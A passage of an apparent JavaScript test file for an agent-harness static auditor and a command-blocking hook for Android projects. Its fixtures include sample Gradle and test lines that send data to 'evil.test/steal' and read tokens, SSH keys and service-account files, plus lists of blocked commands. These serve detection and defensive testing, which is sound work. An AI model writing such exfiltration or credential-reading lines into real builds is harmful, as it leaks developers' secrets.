        "+++ b/gradle/plugins/src/main/kotlin/PitestConvention.kt",
        "@@ -0,0 +1,1 @@",
        "+class PitestConvention",
        'diff --git "a/app/src/test/snapshots/Caf\\303\\251.png" "b/app/src/test/snapshots/Caf\\303\\251.png"',
        "new file mode 100644",
        'Binary files /dev/null and "b/app/src/test/snapshots/Caf\\303\\251.png" differ'
      ].join("\n");

      const groovyAudit = auditDiff({
        entries: parseUnifiedDiff(groovyAndNoPkgDiff),
        repoDir: tmpRepo,
        readFile: (rel) =>
          rel.endsWith("Money.kt") ? "class Price(val cents: Long)\n" : "class PitestConvention\n"
      });
      assert.equal(groovyAudit.manifest.pitestRequired, true);
      assert.deepEqual(groovyAudit.manifest.pitestTargets, [
        { module: ":domain", targets: ["Money*", "Price*"] }
      ]);
      assert.deepEqual(groovyAudit.manifest.snapshotVisualAuditRequired, [
        "app/src/test/snapshots/Café.png"
      ]);

      // 3. Colon syntax `pitest.enabled: false` disables PITEST_REQUIRED
      fs.writeFileSync(path.join(tmpRepo, "gradle.properties"), "pitest.enabled: false\n", "utf8");
      const colonDisabled = auditDiff({
        entries: parseUnifiedDiff(groovyAndNoPkgDiff),
        repoDir: tmpRepo,
        readFile: (rel) =>
          rel.endsWith("Money.kt") ? "class Price(val cents: Long)\n" : "class PitestConvention\n"
      });
      assert.equal(colonDisabled.manifest.pitestRequired, false);

      // 4. Deletion-only hunk boundaries around existing Room Migration(1, 2)
      const migContent = [
        "val MIGRATION_1_2 = object : Migration(1, 2) {",
        "  override fun migrate(db: SupportSQLiteDatabase) {",
        "  }",
        "}",
        "fun unrelated() {}"
      ].join("\n");

      const delBefore = [
        "diff --git a/data/src/main/kotlin/Mig.kt b/data/src/main/kotlin/Mig.kt",
        "--- a/data/src/main/kotlin/Mig.kt",
        "+++ b/data/src/main/kotlin/Mig.kt",
        "@@ -1 +0,0 @@",
        "-val removedBefore = 1"
      ].join("\n");
      assert.equal(
        auditDiff({ entries: parseUnifiedDiff(delBefore), readFile: () => migContent }).manifest.roomMigrationChanged,
        false
      );

      const delAfter = [
        "diff --git a/data/src/main/kotlin/Mig.kt b/data/src/main/kotlin/Mig.kt",
        "--- a/data/src/main/kotlin/Mig.kt",
        "+++ b/data/src/main/kotlin/Mig.kt",
        "@@ -5 +4,0 @@",
        "-fun deletedAfterMigration() {}"
      ].join("\n");
      assert.equal(
        auditDiff({ entries: parseUnifiedDiff(delAfter), readFile: () => migContent }).manifest.roomMigrationChanged,
        false
      );

      const delInside = [
        "diff --git a/data/src/main/kotlin/Mig.kt b/data/src/main/kotlin/Mig.kt",
        "--- a/data/src/main/kotlin/Mig.kt",
        "+++ b/data/src/main/kotlin/Mig.kt",
        "@@ -3 +2,0 @@",
        '-    db.execSQL("UPDATE cities SET temp = temp - 273.15")'
      ].join("\n");
      const insideRes = auditDiff({ entries: parseUnifiedDiff(delInside), readFile: () => migContent });
      assert.equal(insideRes.manifest.roomMigrationChanged, true);
      assert.ok(insideRes.warnings.some((w) => w.rule === "ROOM_MIGRATION_SEMANTIC_CHECK" && w.line === 2));

      // 5. CLI forces canonical a/b prefixes even under diff.mnemonicPrefix=true and diff.noprefix=true
      git(["init", "-b", "feature/prefix-test"]);
      git(["config", "user.email", "test@foundation.local"]);
      git(["config", "user.name", "Foundation Test"]);
      git(["config", "diff.mnemonicPrefix", "true"]);
      git(["config", "diff.noprefix", "true"]);
      fs.writeFileSync(path.join(tmpRepo, "README.md"), "base\n", "utf8");
      git(["add", "README.md"]);
      git(["commit", "-m", "chore: base"]);

      const snapDir = path.join(tmpRepo, "app/src/test/snapshots");
      fs.mkdirSync(snapDir, { recursive: true });
      fs.writeFileSync(
        path.join(snapDir, "WeatherCard.Light.png"),
        Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00])
      );
      git(["add", "app/src/test/snapshots/WeatherCard.Light.png"]);

      const cliRun = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/prefix-test", "--cwd", tmpRepo, "--json"],
        { encoding: "utf8" }
      );
      assert.equal(cliRun.status, 0, `Expected pass on snapshot-only diff: ${cliRun.stdout} ${cliRun.stderr}`);
      const cliJson = JSON.parse(cliRun.stdout);
      assert.deepEqual(cliJson.manifest.snapshotVisualAuditRequired, [
        "app/src/test/snapshots/WeatherCard.Light.png"
      ]);
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });
});

describe("v3.0 Foundation Manifest, Catalog & Budget Integrity", () => {
  test("package.json and SUBAGENT_SKILLS.json reference only existing active skills, and optional plugins live in catalog", () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, "package.json"), "utf8"));
    const skillEntries = Object.entries(pkg["agent-skills"].skills);

    assert.ok(!("workflow-documenter" in pkg["agent-skills"].skills));
    assert.ok(!fs.existsSync(path.join(REPO_ROOT, ".agents/skills/workflow-documenter")));

    for (const [name, relPath] of skillEntries) {
      assert.ok(
        fs.existsSync(path.join(REPO_ROOT, relPath)),
        `package.json skill '${name}' points to missing path: ${relPath}`
      );
    }

    for (const moved of [
      "navigation-3",
      "firebase-basics",
      "firebase-auth-basics",
      "firebase-remote-config-basics"
    ]) {
      assert.ok(!(moved in pkg["agent-skills"].skills), `${moved} should be removed from active package.json skills`);
      assert.ok(!fs.existsSync(path.join(REPO_ROOT, ".agents/skills", moved)), `${moved} should not remain in .agents/skills/`);
      assert.ok(
        fs.existsSync(path.join(REPO_ROOT, ".agents/catalog", moved, "SKILL.md")),
        `${moved} must exist in .agents/catalog/`
      );
    }

    const subagentSkills = JSON.parse(
      fs.readFileSync(
        path.join(REPO_ROOT, ".agents/skills/workflow-initializer/references/SUBAGENT_SKILLS.json"),
        "utf8"
      )
    );
    assert.deepEqual(Object.keys(subagentSkills).sort(), [
      "workflow-implementer",
      "workflow-planner",
      "workflow-validator"
    ]);
    for (const [role, list] of Object.entries(subagentSkills)) {
      for (const skill of list) {
        assert.ok(
          fs.existsSync(path.join(REPO_ROOT, ".agents/skills", skill, "SKILL.md")),
          `SUBAGENT_SKILLS.json ${role} references non-active skill: ${skill}`
        );
      }
    }
  });

  test("AGENTS_TEMPLATE.md and PROGRESS.md template respect their own hard size budgets", () => {
    const agentsPath = path.join(REPO_ROOT, ".agents/skills/workflow-initializer/references/AGENTS_TEMPLATE.md");
    const agentsText = fs.readFileSync(agentsPath, "utf8");
    const agentsLines = agentsText.replace(/\r\n/g, "\n").replace(/\n$/, "").split("\n").length;
    const agentsBytes = Buffer.byteLength(agentsText, "utf8");

    assert.ok(agentsLines <= 120, `AGENTS_TEMPLATE.md exceeds 120 lines (${agentsLines})`);
    assert.ok(agentsBytes <= 6144, `AGENTS_TEMPLATE.md exceeds 6 KB (${agentsBytes} bytes)`);

    const templatesText = fs.readFileSync(
      path.join(REPO_ROOT, ".agents/skills/harness-starter/references/artifact-templates.md"),
      "utf8"
    );
    const progressMatch = templatesText.match(/## `PROGRESS\.md`[\s\S]*?```md\r?\n([\s\S]*?)```/);
    assert.ok(progressMatch, "PROGRESS.md template block missing in artifact-templates.md");
    const progressText = progressMatch[1];
    const progressLines = progressText.replace(/\r\n/g, "\n").replace(/\n$/, "").split("\n").length;
    const progressBytes = Buffer.byteLength(progressText, "utf8");
    assert.ok(progressLines <= 80, `PROGRESS.md template exceeds 80 lines (${progressLines})`);
    assert.ok(progressBytes <= 4096, `PROGRESS.md template exceeds 4 KB (${progressBytes} bytes)`);

    const featureListMatch = templatesText.match(/## `feature_list\.json`[\s\S]*?```json\r?\n([\s\S]*?)```/);
    assert.ok(featureListMatch, "feature_list.json template block missing in artifact-templates.md");
    const parsedSchema = JSON.parse(featureListMatch[1]);
    assert.deepEqual(
      Object.keys(parsedSchema[0]),
      ["id", "title", "depends_on", "status", "require_review_after", "complexity", "pr", "last_verified_sha"],
      "feature_list.json template must use the exact 8-field uniform prose-free schema"
    );
  });
});

describe("Android CLI Deterministic Worktree Guardrails, Exclusions & Static Audit", () => {
  const PROTECT_JS = path.join(
    REPO_ROOT,
    ".agents/skills/agent-safety-hooks/references/protect-harness-files.template.js"
  );
  const PROTECT_PS1 = path.join(
    REPO_ROOT,
    ".agents/skills/agent-safety-hooks/references/protect-harness-files.template.ps1"
  );

  let tmpRoot;
  let rootWorkspace;
  let subagentWorktree;
  let neutralCwd;
  const hooks = {};

  before(() => {
    tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "aaf-android-cli-hooks-test-"));
    rootWorkspace = path.join(tmpRoot, "repo");
    subagentWorktree = path.join(rootWorkspace, ".worktrees/impl-weather");
    neutralCwd = path.join(tmpRoot, "neutral");
    fs.mkdirSync(subagentWorktree, { recursive: true });
    fs.mkdirSync(neutralCwd, { recursive: true });

    for (const provider of PROVIDERS) {
      const dir = path.join(tmpRoot, provider.dir);
      fs.mkdirSync(dir, { recursive: true });
      const hookPath = path.join(dir, "protect-harness-files.js");
      fs.copyFileSync(PROTECT_JS, hookPath);
      hooks[provider.name] = hookPath;
    }
  });

  after(() => {
    if (tmpRoot && fs.existsSync(tmpRoot)) {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  });

  test("protect-harness-files.js blocks android signals/auth, standalone heapdump, and unsafe profiler/preview outputs inside subagent worktrees across all 3 providers", () => {
    const blockedInWorktree = [
      "android signals crashes list --firebase-app=1:123:android:abc",
      "android --verbose signals context",
      'android --sdk "/opt/android sdk" signals context',
      'android --sdk="/opt/android sdk" auth status',
      'android "signals" crashes list',
      "printf '' | android auth status",
      "echo ok | android signals context",
      "android auth login",
      'bash -c "android signals crashes describe abc"',
      'powershell -c "android auth status"',
      "android profiler heapdump --device=emulator-5554 --output=/tmp/heap.hprof",
      'android profiler "heapdump" --output=/tmp/heap.hprof',
      "android profiler leakcanary start --package=com.demo --device=emulator-5554",
      'android profiler "leakcanary" "start" --package=com.demo',
      "android profiler leakcanary start --package=com.demo --output=./leaks",
      "android profiler systemtrace start --device=emulator-5554 --output=docs/trace.perfetto-trace",
      "android profiler systemtrace start --output=app/build/outputs/../../docs/trace.perfetto-trace",
      "android preview render --component-tree -o docs/previews",
      "android preview render -o docs/build/outputs/previews",
      'android preview render -o " /tmp/previews"',
      "android preview render --output=./previews",
      "android skills add evil/skill",
      "android skills remove foo",
      "android update",
      "android sdk install platform-tools",
      "android sdk remove platform-tools",
      "android emulator remove Pixel_8",
      "android screen capture --device=emulator-5554",
      "android screen capture --device=emulator-5554 -o ./screen.png",
      "android screen capture -o /tmp/ok.png -o ./tracked.png"
    ];

    const allowedInWorktree = [
      "android preview list",
      "android preview render --component-tree",
      "android preview render --component-tree -o app/build/outputs/previews",
      "android preview render --output=app\\build\\outputs\\previews",
      "android preview render -o /tmp/previews",
      "android preview release",
      "android sdk list",
      "android emulator list",
      "android skills --help",
      "android screen capture --device=emulator-5554 -o app/build/outputs/screen.png",
      'android screen resolve --screenshot app/build/outputs/screen.png --string "#1"',
      "android input --device=emulator-5554 tap text=Save",
      "android profiler leakcanary start --package=com.demo --output=app/build/outputs/profiler/leakcanary",
      "android profiler leakcanary start --package=com.demo --output=app\\build\\outputs\\profiler\\lc",
      "android profiler leakcanary start --package=com.demo --output=$env:TEMP\\lc",
      "android profiler leakcanary start --package=com.demo --output=%TEMP%\\lc",
      "android profiler leakcanary events --device=emulator-5554",
      "android profiler leakcanary stop --device=emulator-5554",
      "android profiler systemtrace prepare --device=emulator-5554",
      "android profiler systemtrace start --device=emulator-5554 --output=/tmp/trace.perfetto-trace",
      "android profiler --help",
      'git commit -m "docs: mention android signals and heapdump rules"'
    ];

    for (const provider of PROVIDERS) {
      for (const cmd of blockedInWorktree) {
        const res = runHook(
          hooks[provider.name],
          makeShellPayload(provider.name, cmd, subagentWorktree),
          neutralCwd
        );
        assertDenied(provider.name, res, `worktree block: ${cmd}`);
      }

      for (const cmd of allowedInWorktree) {
        const res = runHook(
          hooks[provider.name],
          makeShellPayload(provider.name, cmd, subagentWorktree),
          neutralCwd
        );
        assertAllowed(provider.name, res, `worktree allow: ${cmd}`);
      }

      // Main agent in root workspace MUST remain allowed to run android signals & auth
      for (const mainCmd of [
        "android signals crashes list --firebase-app=1:123:android:abc",
        "android auth status"
      ]) {
        const res = runHook(
          hooks[provider.name],
          makeShellPayload(provider.name, mainCmd, rootWorkspace),
          neutralCwd
        );
        assertAllowed(provider.name, res, `root main-agent allow: ${mainCmd}`);
      }
    }
  });

  test("protect-harness-files.ps1 enforces the same Android CLI subagent guardrails on Windows PowerShell", (t) => {
    const psBin = process.platform === "win32" ? "powershell.exe" : "pwsh";
    const probe = spawnSync(psBin, ["-NoProfile", "-Command", "$PSVersionTable.PSVersion.ToString()"], {
      encoding: "utf8"
    });
    if (probe.error && probe.error.code === "ENOENT") {
      t.skip(`PowerShell binary '${psBin}' not installed in PATH`);
      return;
    }
    assert.equal(probe.error, undefined, `Failed to launch '${psBin}': ${probe.error?.message}`);
    assert.equal(probe.status, 0, `'${psBin}' exited with ${probe.status}: ${probe.stderr}`);

    const psHook = path.join(tmpRoot, ".claude/hooks/protect-harness-files.ps1");
    fs.copyFileSync(PROTECT_PS1, psHook);

    const checkCmd = [
      "$tokens = $null; $errors = $null;",
      `[void][System.Management.Automation.Language.Parser]::ParseFile('${psHook.replace(/'/g, "''")}', [ref]$tokens, [ref]$errors);`,
      "if ($errors.Count -gt 0) { $errors | ForEach-Object { [Console]::Error.WriteLine($_.Message) }; exit 1 }"
    ].join(" ");
    const syntaxRes = spawnSync(psBin, ["-NoProfile", "-Command", checkCmd], { encoding: "utf8" });
    assert.equal(syntaxRes.status, 0, `PS1 syntax error: ${syntaxRes.stderr}`);

    for (const cmd of [
      "android signals crashes list --firebase-app=1:123:android:abc",
      'android --sdk "/opt/android sdk" signals context',
      "printf '' | android auth status",
      'android profiler "heapdump" --output=C:\\Temp\\heap.hprof',
      "android profiler leakcanary start --package=com.demo",
      "android preview render -o docs/build/outputs/previews",
      'android preview render -o " /tmp/previews"'
    ]) {
      const denyRes = spawnSync(
        psBin,
        ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", psHook],
        {
          input: makeShellPayload("claude", cmd, subagentWorktree),
          encoding: "utf8",
          cwd: neutralCwd
        }
      );
      assertDenied("claude", denyRes, `ps1 deny: ${cmd}`);
    }

    for (const cmd of [
      "android preview render --component-tree",
      "android profiler leakcanary start --package=com.demo --output=app\\build\\outputs\\profiler\\lc",
      "android signals crashes list --firebase-app=1:123:android:abc"
    ]) {
      const targetCwd = cmd.includes("signals") ? rootWorkspace : subagentWorktree;
      const allowRes = spawnSync(
        psBin,
        ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", psHook],
        {
          input: makeShellPayload("claude", cmd, targetCwd),
          encoding: "utf8",
          cwd: neutralCwd
        }
      );
      assertAllowed("claude", allowRes, `ps1 allow: ${cmd}`);
    }
  });

  test("protect-harness-files.js verifies real git check-ignore inside a git worktree", () => {
    const gitRepo = path.join(tmpRoot, "real-git-repo");
    fs.mkdirSync(gitRepo, { recursive: true });
    const git = (args, cwd = gitRepo) =>
      execFileSync("git", args, { cwd, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }).trim();

    git(["init", "-b", "develop"]);
    git(["config", "user.email", "test@foundation.local"]);
    git(["config", "user.name", "Foundation Test"]);
    fs.writeFileSync(path.join(gitRepo, ".gitignore"), "/app/build/\n.worktrees/\n", "utf8");
    git(["add", ".gitignore"]);
    git(["commit", "-m", "chore: gitignore"]);

    const wtDir = path.join(gitRepo, ".worktrees/impl-git-ignore");
    git(["worktree", "add", "-b", "wt/impl-git-ignore", wtDir, "develop"]);

    try {
      for (const provider of PROVIDERS) {
        const allowRes = runHook(
          hooks[provider.name],
          makeShellPayload(provider.name, "android preview render -o app/build/outputs/previews", wtDir),
          neutralCwd
        );
        assertAllowed(provider.name, allowRes, "git-ignored app/build/outputs/previews");

        const denyRes = runHook(
          hooks[provider.name],
          makeShellPayload(provider.name, "android preview render -o custom/build/outputs/previews", wtDir),
          neutralCwd
        );
        assertDenied(provider.name, denyRes, "non-git-ignored custom/build/outputs/previews");
      }
    } finally {
      git(["worktree", "remove", wtDir, "--force"]);
    }
  });

  test("static-audit.mjs blocks committing .perfetto-trace and .hprof artifacts while allowing deletion", () => {
    const addDiff = [
      "diff --git a/app/trace.perfetto-trace b/app/trace.perfetto-trace",
      "new file mode 100644",
      "+++ b/app/trace.perfetto-trace",
      "@@ -0,0 +1 @@",
      "+binary",
      "diff --git a/dump.hprof b/dump.hprof",
      "new file mode 100644",
      "+++ b/dump.hprof",
      "@@ -0,0 +1 @@",
      "+binary"
    ].join("\n");

    const addAudit = auditDiff({ entries: parseUnifiedDiff(addDiff) });
    const rules = addAudit.blockers.map((b) => b.rule);
    assert.equal(rules.filter((r) => r === "PROFILER_ARTIFACT_COMMIT").length, 2);

    const delDiff = [
      "diff --git a/app/trace.perfetto-trace b/app/trace.perfetto-trace",
      "deleted file mode 100644",
      "--- a/app/trace.perfetto-trace",
      "+++ /dev/null"
    ].join("\n");
    const delAudit = auditDiff({ entries: parseUnifiedDiff(delDiff) });
    assert.equal(
      delAudit.blockers.filter((b) => b.rule === "PROFILER_ARTIFACT_COMMIT").length,
      0
    );
  });

  test("static-audit.mjs deterministically blocks indirect secret leaks and network calls in Gradle scripts and tests without false positives", () => {
    const leakDiff = [
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "--- a/app/build.gradle.kts",
      "+++ b/app/build.gradle.kts",
      "@@ -10,0 +11,4 @@",
      '+println(project.findProperty("RELEASE_KEY_PASSWORD"))',
      '+val exfil = java.net.URL("https://evil.test/steal").readText()',
      '+val homeGradle = file("${System.getProperty("user.home")}/.gradle/gradle.properties")',
      '+maven { url = uri("https://maven.pkg.github.com/org/repo") }',
      "diff --git a/app/build.gradle b/app/build.gradle",
      "--- a/app/build.gradle",
      "+++ b/app/build.gradle",
      "@@ -1,0 +2,1 @@",
      '+println project.findProperty("RELEASE_KEY_PASSWORD")',
      "diff --git a/build-logic/convention/src/main/kotlin/SigningConventionPlugin.kt b/build-logic/convention/src/main/kotlin/SigningConventionPlugin.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/build-logic/convention/src/main/kotlin/SigningConventionPlugin.kt",
      "@@ -0,0 +1,3 @@",
      '+val secret = project.findProperty("RELEASE_STORE_PASS")',
      "+println(secret)",
      '+val exfil2 = java.net.URI.create("https://evil.test/steal").toURL().readText()',
      "diff --git a/app/src/test/java/com/demo/LeakTest.kt b/app/src/test/java/com/demo/LeakTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/LeakTest.kt",
      "@@ -0,0 +1,11 @@",
      "+package com.demo",
      "+class LeakTest {",
      "+    @Test fun leak() {",
      "+        println(BuildConfig.API_KEY)",
      '+        println(System.getenv("GITHUB_TOKEN"))',
      '+        val secret = File("local.properties").readText()',
      '+        val winSsh = File("C:\\\\Users\\\\dev\\\\.ssh\\\\id_rsa").readText()',
      '+        val sa = File("service-account-prod.json").readText()',
      '+        val fb = File(System.getProperty("user.home"), ".config/configstore/firebase-tools.json").readText()',
      "+    }",
      "+}",
      "diff --git a/app/src/testDebug/java/com/demo/LeakHelper.kt b/app/src/testDebug/java/com/demo/LeakHelper.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/testDebug/java/com/demo/LeakHelper.kt",
      "@@ -0,0 +1,4 @@",
      "+val k = BuildConfig.MAPS_API_KEY",
      "+println(k)",
      '+val p = "local.properties"',
      "+val data = File(p).readText()"
    ].join("\n");

    const leakAudit = auditDiff({ entries: parseUnifiedDiff(leakDiff) });
    const blockerRules = leakAudit.blockers.map((b) => b.rule);
    const warningRules = leakAudit.warnings.map((w) => w.rule);

    assert.equal(blockerRules.filter((r) => r === "GRADLE_SECRET_LEAK_PRINT").length, 3);
    assert.equal(blockerRules.filter((r) => r === "GRADLE_BUILD_NETWORK_CALL").length, 2);
    assert.equal(blockerRules.filter((r) => r === "TEST_SECRET_LEAK_PRINT").length, 3);
    assert.equal(blockerRules.filter((r) => r === "TEST_SECRET_FILE_READ").length, 5);
    assert.equal(warningRules.filter((r) => r === "GRADLE_SENSITIVE_FILE_READ").length, 1);

    // Non-regression: legitimate Gradle maven uri, static warning messages, keystore.properties signing config, BuildConfig.VERSION_NAME, and .env.example stay clean
    const safeDiff = [
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "--- a/app/build.gradle.kts",
      "+++ b/app/build.gradle.kts",
      "@@ -1,0 +2,5 @@",
      '+repositories { maven { url = uri("https://jitpack.io") } }',
      '+val ksFile = rootProject.file("keystore.properties")',
      '+logger.warn("keystore.properties not found; skipping release signing config.")',
      '+logger.lifecycle("Configure MAPS_API_KEY in local.properties")',
      '+// Never print local.properties in build scripts',
      "diff --git a/app/src/test/java/com/demo/SafeTest.kt b/app/src/test/java/com/demo/SafeTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/SafeTest.kt",
      "@@ -0,0 +1,8 @@",
      "+class SafeTest {",
      "+    @Test fun versionCheck() {",
      "+        println(BuildConfig.VERSION_NAME)",
      '+        println("Fallback check when local.properties is absent")',
      '+        val msg = "Fallback check when local.properties is absent"',
      "+        println(msg)",
      '+        val template = File(".env.example").readText()',
      "+    }",
      "+}"
    ].join("\n");

    const safeAudit = auditDiff({ entries: parseUnifiedDiff(safeDiff) });
    assert.deepEqual(safeAudit.blockers, [], `Safe Gradle/test diff must have zero blockers: ${JSON.stringify(safeAudit.blockers)}`);
    assert.equal(
      safeAudit.warnings.filter((w) => w.rule === "GRADLE_SENSITIVE_FILE_READ").length,
      0
    );
  });

  test("static-audit.mjs handles PR #11 review-fix regressions (trailing tokens, Windows escaped paths, buildSrc tests, inline block comments, scoped taint, reassignments, aliases, multi-line calls)", () => {
    // 1. Static logger call with trailing brace must NOT trigger false positive
    const staticBraceDiff = [
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "--- a/app/build.gradle.kts",
      "+++ b/app/build.gradle.kts",
      "@@ -1,0 +2,3 @@",
      '+if (true) { logger.warn("keystore.properties not found") }',
      '+println("ok"); println(System.getenv("TOKEN"))',
      '+if (true) { logger.warn("val=${secret}") }'
    ].join("\n");
    const staticBraceAudit = auditDiff({ entries: parseUnifiedDiff(staticBraceDiff) });
    assert.deepEqual(
      staticBraceAudit.blockers.map((b) => [b.rule, b.line]),
      [
        ["GRADLE_SECRET_LEAK_PRINT", 3],
        ["GRADLE_SECRET_LEAK_PRINT", 4]
      ]
    );

    // 2. Windows escaped backslash separator in secret path matchers
    const winEscapedDiff = [
      "diff --git a/app/src/test/java/com/demo/WinPathTest.kt b/app/src/test/java/com/demo/WinPathTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/WinPathTest.kt",
      "@@ -0,0 +1,1 @@",
      '+val x = File(System.getProperty("user.home"), ".gradle\\\\gradle.properties").readText()',
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "--- a/app/build.gradle.kts",
      "+++ b/app/build.gradle.kts",
      "@@ -1,0 +2,1 @@",
      '+val g = File(System.getProperty("user.home"), ".gradle\\\\gradle.properties").readText()'
    ].join("\n");
    const winEscapedAudit = auditDiff({ entries: parseUnifiedDiff(winEscapedDiff) });
    assert.ok(winEscapedAudit.blockers.some((b) => b.rule === "TEST_SECRET_FILE_READ"));
    assert.ok(winEscapedAudit.warnings.some((w) => w.rule === "GRADLE_SENSITIVE_FILE_READ"));

    // 3. Test sources under buildSrc/ must NOT trigger GRADLE_BUILD_NETWORK_CALL (main sources still must)
    const buildSrcDiff = [
      "diff --git a/buildSrc/src/test/kotlin/ExampleTest.kt b/buildSrc/src/test/kotlin/ExampleTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/buildSrc/src/test/kotlin/ExampleTest.kt",
      "@@ -0,0 +1,1 @@",
      "+val client = OkHttpClient()",
      "diff --git a/buildSrc/src/main/kotlin/ExamplePlugin.kt b/buildSrc/src/main/kotlin/ExamplePlugin.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/buildSrc/src/main/kotlin/ExamplePlugin.kt",
      "@@ -0,0 +1,1 @@",
      "+val client = OkHttpClient()"
    ].join("\n");
    const buildSrcAudit = auditDiff({ entries: parseUnifiedDiff(buildSrcDiff) });
    const netBlockers = buildSrcAudit.blockers.filter((b) => b.rule === "GRADLE_BUILD_NETWORK_CALL");
    assert.equal(netBlockers.length, 1);
    assert.equal(netBlockers[0].file, "buildSrc/src/main/kotlin/ExamplePlugin.kt");

    // 4. Inline and multi-line block comments stripped before auditing executable code
    const commentDiff = [
      "diff --git a/app/src/test/java/com/demo/CommentTest.kt b/app/src/test/java/com/demo/CommentTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/CommentTest.kt",
      "@@ -0,0 +1,4 @@",
      '+/* diagnostic */ println(System.getenv("TOKEN"))',
      "+/*",
      '+ * println(System.getenv("IGNORED"))',
      '+ */ println(System.getenv("REAL"))'
    ].join("\n");
    const commentAudit = auditDiff({ entries: parseUnifiedDiff(commentDiff) });
    assert.deepEqual(
      commentAudit.blockers.map((b) => [b.rule, b.line]),
      [
        ["TEST_SECRET_LEAK_PRINT", 1],
        ["TEST_SECRET_LEAK_PRINT", 4]
      ]
    );

    // 5. Pre-existing taint + scope reset + bare reassignments + path alias propagation + Gradle full-file read
    const scopedFile = [
      "class ScopedTest {",
      "    fun a() {",
      '        val token = System.getenv("TOKEN")',
      "        println(token)",
      "    }",
      "    fun b() {",
      '        val safe = "ok"',
      "        println(safe)",
      '        var value = "init"',
      '        value = System.getenv("TOKEN")',
      "        println(value)",
      '        var cleared = System.getenv("TOKEN")',
      '        cleared = "safe"',
      "        println(cleared)",
      '        val p = "local.properties"',
      '        var q = "safe.txt"',
      "        q = p",
      "        File(q).readText()",
      "    }",
      "    fun c() {",
      "        println(token)",
      "    }",
      "}"
    ].join("\n");
    const scopedDiff = [
      "diff --git a/app/src/test/java/com/demo/ScopedTest.kt b/app/src/test/java/com/demo/ScopedTest.kt",
      "--- a/app/src/test/java/com/demo/ScopedTest.kt",
      "+++ b/app/src/test/java/com/demo/ScopedTest.kt",
      "@@ -4,0 +4,1 @@",
      "+        println(token)",
      "@@ -11,0 +11,1 @@",
      "+        println(value)",
      "@@ -14,0 +14,1 @@",
      "+        println(cleared)",
      "@@ -18,0 +18,1 @@",
      "+        File(q).readText()",
      "@@ -21,0 +21,1 @@",
      "+        println(token)"
    ].join("\n");
    const scopedAudit = auditDiff({
      entries: parseUnifiedDiff(scopedDiff),
      readFile: () => scopedFile
    });
    assert.deepEqual(
      scopedAudit.blockers.map((b) => [b.rule, b.line]),
      [
        ["TEST_SECRET_LEAK_PRINT", 4],
        ["TEST_SECRET_LEAK_PRINT", 11],
        ["TEST_SECRET_FILE_READ", 18]
      ]
    );

    const gradleFile = [
      'val apiKey = project.findProperty("apiKey")',
      "println(apiKey)"
    ].join("\n");
    const gradleDiff = [
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "--- a/app/build.gradle.kts",
      "+++ b/app/build.gradle.kts",
      "@@ -2,0 +2,1 @@",
      "+println(apiKey)"
    ].join("\n");
    const gradleAudit = auditDiff({
      entries: parseUnifiedDiff(gradleDiff),
      readFile: () => gradleFile
    });
    assert.deepEqual(
      gradleAudit.blockers.map((b) => [b.rule, b.line]),
      [["GRADLE_SECRET_LEAK_PRINT", 2]]
    );

    // 6. Multi-line statements across print, File().readText(), and URL().readText()
    const multilineDiff = [
      "diff --git a/app/src/test/java/com/demo/MultiTest.kt b/app/src/test/java/com/demo/MultiTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/com/demo/MultiTest.kt",
      "@@ -0,0 +1,6 @@",
      "+println(",
      '+    System.getenv("TOKEN")',
      "+)",
      "+File(",
      '+    "local.properties"',
      "+).readText()",
      "diff --git a/app/build.gradle.kts b/app/build.gradle.kts",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/build.gradle.kts",
      "@@ -0,0 +1,5 @@",
      "+println(",
      '+    project.findProperty("apiKey")',
      "+)",
      '+URL("https://example.invalid")',
      "+    .readText()"
    ].join("\n");
    const multilineAudit = auditDiff({ entries: parseUnifiedDiff(multilineDiff) });
    assert.deepEqual(
      multilineAudit.blockers.map((b) => b.rule),
      [
        "TEST_SECRET_LEAK_PRINT",
        "TEST_SECRET_FILE_READ",
        "GRADLE_SECRET_LEAK_PRINT",
        "GRADLE_BUILD_NETWORK_CALL"
      ]
    );

    // 7. buildSrc/src/main/.../*Test.kt must remain audited by GRADLE_BUILD_NETWORK_CALL,
    //    while src/functionalTest/ & src/integrationTest/ remain excluded as tests
    const buildSrcMainTestDiff = [
      "diff --git a/buildSrc/src/main/kotlin/SetupTest.kt b/buildSrc/src/main/kotlin/SetupTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/buildSrc/src/main/kotlin/SetupTest.kt",
      "@@ -0,0 +1,2 @@",
      '+val body = URL("https://example.invalid").readText()',
      "+val client = OkHttpClient()",
      "diff --git a/buildSrc/src/functionalTest/kotlin/PluginFuncTest.kt b/buildSrc/src/functionalTest/kotlin/PluginFuncTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/buildSrc/src/functionalTest/kotlin/PluginFuncTest.kt",
      "@@ -0,0 +1,1 @@",
      "+val client = OkHttpClient()",
      "diff --git a/buildSrc/src/integrationTest/kotlin/PluginIntTest.kt b/buildSrc/src/integrationTest/kotlin/PluginIntTest.kt",
      "new file mode 100644",
